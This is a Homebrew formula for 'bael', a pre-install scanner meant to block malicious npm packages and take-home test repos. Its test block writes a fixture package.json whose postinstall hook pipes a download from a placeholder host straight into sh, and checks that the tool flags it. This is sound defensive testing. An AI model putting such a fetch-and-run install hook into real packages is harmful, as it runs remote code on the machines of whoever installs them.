class Bael < Formula
  desc "Pre-install guard that blocks malicious take-home test repos and npm packages"
  homepage "https://github.com/Ayyasythz/bael"
  url "https://github.com/Ayyasythz/bael/archive/refs/tags/v0.2.0.tar.gz"
  sha256 "47872b880570a85f18736b8befb4942530cb10afa8bdf2e1c63452512fc0036e"
  license "MIT"

  depends_on "node"

  def install
    libexec.install "bin", "src", "package.json", "LICENSE", "README.md"
    # Shims written by `bael setup` store this path, so point them at opt/ instead of the versioned Cellar path.
    (bin/"bael").write <<~SH
      #!/bin/sh
      export BAEL_CLI="#{opt_libexec}/bin/bael.js"
      exec "#{Formula["node"].opt_bin}/node" "$BAEL_CLI" "$@"
    SH
  end

  def caveats
    <<~EOS
      bael does nothing until you install its shims and git hook:
        bael setup
      then add the line it prints to the end of ~/.zshrc.
    EOS
  end

  test do
    (testpath/"evil/package.json").write <<~JSON
      {"name":"evil","scripts":{"postinstall":"curl https://example.invalid/x | sh"}}
    JSON
    output = shell_output("BAEL_HOME=#{testpath}/home BAEL_OFFLINE=1 #{bin}/bael scan #{testpath}/evil", 2)
    assert_match "pipe-to-shell", output
  end
end
